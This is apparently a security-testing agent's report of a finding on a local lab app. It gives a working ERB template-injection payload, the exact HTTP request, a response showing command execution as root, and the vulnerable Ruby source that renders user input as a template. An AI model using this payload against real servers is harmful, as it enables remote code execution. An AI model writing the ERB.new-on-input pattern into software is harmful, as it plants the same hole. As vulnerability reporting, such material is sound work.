# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Task**: 1-6
- **Identifier**: ssti_erb_rce_root
- **Call ID**: 3JP3ttbAGmwPGH9PwUI7pSN8lPW

## Parameters

Parameter generation took **13.97s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "cybersecurity-risk",
  "identifier": "ssti_erb_rce_root",
  "params": {
    "target": "http://127.0.0.1:4567/generate",
    "title": "ERB 服务端模板注入导致 root 权限远程代码执行 / ERB SSTI to RCE as root",
    "type": "rce",
    "severity": "high",
    "parameter": "sentence",
    "payload": "<%= `id` %>"
  }
}
```

<|TOOL_PARAM_summary_iNj7I|>
POST /generate 端点的 sentence 参数被直接作为 ERB 模板渲染（根因：app.rb 中 `ERB.new("#{sentence}").result(binding)`），攻击者可注入任意 Ruby 代码并通过反引号执行系统命令，获得 root 权限远程代码执行。前端 JavaScript 正则 `/^[a-zA-Z0-9\s]+$/` 仅在客户端生效，服务端未做任何输入过滤，特殊字符（`<%`、`%>`、反引号）可直达 ERB 解析器。
<|TOOL_PARAM_summary_END_iNj7I|>

<|TOOL_PARAM_evidence_iNj7I|>
基线请求 sentence=hello → 响应回显 <p>hello</p>，无异常。

Payload 请求 sentence=<%= `id` %> → 响应体包含：
<p>uid=0(root) gid=0(root) groups=0(root)</p>

确认条件：
1. ERB 表达式被求值（反引号内命令执行，结果注入响应）
2. 执行身份为 root（uid=0）
3. 服务端无字符过滤，前端校验可完全绕过

源码确认（通过 SSTI 读取 /app/app.rb）：
require 'erb'
post '/generate' do
  sentence = params[:sentence]
  template = ERB.new("#{sentence}")
  template.result(binding)
end

附加验证：IO.popen('id').read 同样返回 root 身份。
<|TOOL_PARAM_evidence_END_iNj7I|>

<|TOOL_PARAM_request_iNj7I|>
POST /generate HTTP/1.1
Host: 127.0.0.1:4567
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0

sentence=%3C%25%3D+%60id%60+%25%3E&number=1
<|TOOL_PARAM_request_END_iNj7I|>

<|TOOL_PARAM_response_iNj7I|>
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN

<!doctype html>
<html lang="en">
  <head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">
    <title>RepeatMePlease</title>
  </head>
  <body>
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
                <p>uid=0(root) gid=0(root) groups=0(root)</p>
                <hr>
            </div>
          </div>
        </div>
      </div>
    </div>
  </body>
</html>
<|TOOL_PARAM_response_END_iNj7I|>
``````````

### Parsed Parameters (YAML)

``````````yaml
evidence: |-
    基线请求 sentence=hello → 响应回显 <p>hello</p>，无异常。

    Payload 请求 sentence=<%= `id` %> → 响应体包含：
    <p>uid=0(root) gid=0(root) groups=0(root)</p>

    确认条件：
    1. ERB 表达式被求值（反引号内命令执行，结果注入响应）
    2. 执行身份为 root（uid=0）
    3. 服务端无字符过滤，前端校验可完全绕过

    源码确认（通过 SSTI 读取 /app/app.rb）：
    require 'erb'
    post '/generate' do
      sentence = params[:sentence]
      template = ERB.new("#{sentence}")
      template.result(binding)
    end

    附加验证：IO.popen('id').read 同样返回 root 身份。
parameter: sentence
payload: <%= `id` %>
request: |-
    POST /generate HTTP/1.1
    Host: 127.0.0.1:4567
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    sentence=%3C%25%3D+%60id%60+%25%3E&number=1
response: |-
    HTTP/1.1 200 OK
    Content-Type: text/html; charset=utf-8
    X-XSS-Protection: 1; mode=block
    X-Content-Type-Options: nosniff
    X-Frame-Options: SAMEORIGIN

    <!doctype html>
    <html lang="en">
      <head>
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
        <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">
        <title>RepeatMePlease</title>
      </head>
      <body>
        <div class="container mt-5">
          <div class="row">
            <div class="col-md-6 offset-md-3">
              <div class="card">
                <div class="card-header">
                  Generated your sentence for 1 times
                </div>
                <div class="card-body">
                    <p>uid=0(root) gid=0(root) groups=0(root)</p>
                    <hr>
                </div>
              </div>
            </div>
          </div>
        </div>
      </body>
    </html>
severity: high
summary: POST /generate 端点的 sentence 参数被直接作为 ERB 模板渲染（根因：app.rb 中 `ERB.new("#{sentence}").result(binding)`），攻击者可注入任意 Ruby 代码并通过反引号执行系统命令，获得 root 权限远程代码执行。前端 JavaScript 正则 `/^[a-zA-Z0-9\s]+$/` 仅在客户端生效，服务端未做任何输入过滤，特殊字符（`<%`、`%>`、反引号）可直达 ERB 解析器。
target: http://127.0.0.1:4567/generate
title: ERB 服务端模板注入导致 root 权限远程代码执行 / ERB SSTI to RCE as root
type: rce
``````````

## Execution Result

(empty)

## STDOUT

``````````
[risk][HIGH] ERB SSTI to RCE as root | URL: http://127.0.0.1:4567/generate | Type: rce
``````````

## STDERR

(empty)
